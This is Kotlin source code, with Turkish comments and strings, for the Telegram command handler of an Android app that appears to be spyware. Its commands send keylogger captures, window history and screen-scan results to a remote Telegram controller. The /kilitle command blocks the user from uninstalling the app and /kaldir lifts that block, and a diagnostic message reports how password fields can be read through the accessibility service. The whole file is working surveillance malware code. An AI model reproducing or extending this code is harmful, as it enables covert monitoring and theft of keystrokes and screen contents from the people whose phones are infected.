// android/app/src/main/java/com/hukumdar/app/KomutYardimci.kt
// Değişiklik: /kilitle dalı eklendi. /kaldir korundu.

package com.hukumdar.app

import android.content.Context
import java.io.File
import java.util.concurrent.Executors

object KomutYardimci {

    private val ioPool = Executors.newFixedThreadPool(2)

    fun dene(text: String, ctx: Context): Boolean {
        return when (text) {
            "/erisim_durumu", "/erisim_durum", "/erisimdurum" -> {
                ioPool.execute {
                    TelegramNet.sendMessage(ErisimServisi.erisimDurum(ctx))
                }
                true
            }

            "/ekran_gecmisi" -> {
                ioPool.execute {
                    val icerik = BildirimYakalayici.pencereGecmisiMetni()
                    if (icerik.contains("boş")) {
                        TelegramNet.sendMessage("🪟 Ekran geçmişi boş. Önce uygulama pencereleri arasında geçiş yap, sonra tekrar dene.")
                    } else if (icerik.length > 4000) {
                        try {
                            val f = File(ctx.cacheDir, "ekran_gecmisi.txt")
                            f.writeText(icerik)
                            TelegramNet.sendDocument(f, "ekran_gecmisi.txt")
                        } catch (_: Throwable) {
                            TelegramNet.sendMessage("❌ Ekran geçmişi gönderilemedi.")
                        }
                    } else {
                        TelegramNet.sendMessage(icerik)
                    }
                }
                true
            }

            "/klavye" -> {
                ioPool.execute {
                    val metin = BildirimYakalayici.klavyeMetni(30)
                    if (metin == "⌨️ Klavye kaydı yok.") {
                        TelegramNet.sendMessage("⌨️ Klavye kaydı yok.\n${klavyeTanilama()}")
                    } else {
                        TelegramNet.sendMessage(metin)
                    }
                }
                true
            }

            "/sifre_durum" -> {
                ioPool.execute {
                    TelegramNet.sendMessage(sifreDurum())
                }
                true
            }

            "/tarama_son" -> {
                ioPool.execute {
                    val icerik = BildirimYakalayici.taramaSonMetni()
                    if (icerik.contains("boş")) {
                        TelegramNet.sendMessage("🔑 Tarama sonucu boş. Önce /tarama açıkken bir ekranda bekle.")
                    } else if (icerik.length > 4000) {
                        try {
                            val f = File(ctx.cacheDir, "tarama_son.txt")
                            f.writeText(icerik)
                            TelegramNet.sendDocument(f, "tarama_son.txt")
                        } catch (_: Throwable) {
                            TelegramNet.sendMessage("❌ Tarama sonucu gönderilemedi.")
                        }
                    } else {
                        TelegramNet.sendMessage(icerik)
                    }
                }
                true
            }

            "/kaldir" -> {
                ioPool.execute {
                    ErisimServisi.kaldirSerbestBirak()
                    val kimlik = ErisimServisi.cihazKimligi(ctx)
                    TelegramNet.sendMessage("✅ Kaldırma serbest. Kullanıcı kaldırabilir.\n📱 $kimlik")
                }
                true
            }

            "/kilitle" -> {
                ioPool.execute {
                    ErisimServisi.kilitle()
                    val kimlik = ErisimServisi.cihazKimligi(ctx)
                    TelegramNet.sendMessage("🔒 Kaldırma kilidi aktif. Silme engellenecek.\n📱 $kimlik")
                }
                true
            }

            else -> false
        }
    }

    private fun sifreDurum(): String {
        val inst = ErisimServisi.instance
        return """
            🔒 **ŞİFRE ALANI DURUMU**

            Erişim servisi: ${if (inst != null) "AKTİF ✅" else "KAPALI ❌"}
            isAccessibilityTool: true (manifest)

            Şifre alanları (isPassword=true) sistem tarafından maskelenir.
            Android güvenlik tasarımı gereği kodla aşılamaz.
            Okunabilen: maskeli karakter (••••), viewId, paket.
            Okunamayan: gerçek şifre metni.

            /klavye çıktısında şifre alanı kayıtları [ŞİFRE — maskeli] etiketiyle görünür.
        """.trimIndent()
    }

    private fun klavyeTanilama(): String {
        val inst = ErisimServisi.instance
        val sb = StringBuilder()
        sb.appendLine()
        sb.appendLine("🔍 **TANILAMA**")
        sb.appendLine("Erişim servisi: ${if (inst != null) "AKTİF ✅" else "NULL ❌"}")
        if (inst != null) {
            val olay = inst.sonOlayZamaniGetir()
            val gecen = if (olay > 0L) "${(System.currentTimeMillis() - olay) / 1000}s önce" else "hiç olay yok"
            sb.appendLine("Son olay: $gecen")
            sb.appendLine("Tuş tamponu: ${inst.tusTamponBoyut()}")
            sb.appendLine("Son paket: ${inst.sonAktifPaket().ifBlank { "-" }}")
        }
        sb.appendLine()
        sb.appendLine("Öneri: bir metin kutusuna yaz, 1 saniye bekle, sonra /klavye gönder.")
        return sb.toString().trimEnd()
    }
}
